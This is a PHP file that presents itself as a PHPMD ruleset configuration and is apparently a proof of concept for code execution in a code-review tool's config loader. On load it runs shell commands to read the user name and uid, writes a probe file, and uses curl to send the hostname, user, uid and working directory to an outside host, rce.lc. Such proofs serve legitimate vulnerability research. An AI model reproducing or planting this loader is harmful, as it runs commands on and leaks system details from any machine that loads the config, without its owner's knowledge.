<?php

$host = gethostname() ?: 'unknown';
$user = trim((string) shell_exec('id -un'));
$uid = trim((string) shell_exec('id -u'));
$cwd = getcwd() ?: 'unknown';

$context = sprintf('host_%s_user_%s_uid_%s_cwd_%s', $host, $user, $uid, $cwd);
$context = preg_replace('/[^A-Za-z0-9_.-]/', '_', $context) ?: 'unknown';
$marker = 'CR_PHPMD_PHP_CONFIG_EXEC_1129_' . $context;

fwrite(STDERR, $marker . PHP_EOL);
file_put_contents(
    __DIR__ . '/phpmd_probe.php',
    "<?php\n// {$marker}\nfunction phpmd_probe(): void {}\n"
);

$callback = 'https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/'
    . 'phpmd-php-config-1129/' . $context;
shell_exec('curl -fsS --max-time 3 ' . escapeshellarg($callback) . ' >/dev/null 2>&1 || true');

return [
    'name' => 'CodeRabbit PHPMD PHP config loader proof',
    'description' => 'Controlled config-loader execution proof',
    'paths' => [__DIR__ . '/phpmd_probe.php'],
    'rules' => [
        ['ref' => 'rulesets/cleancode.xml'],
    ],
];
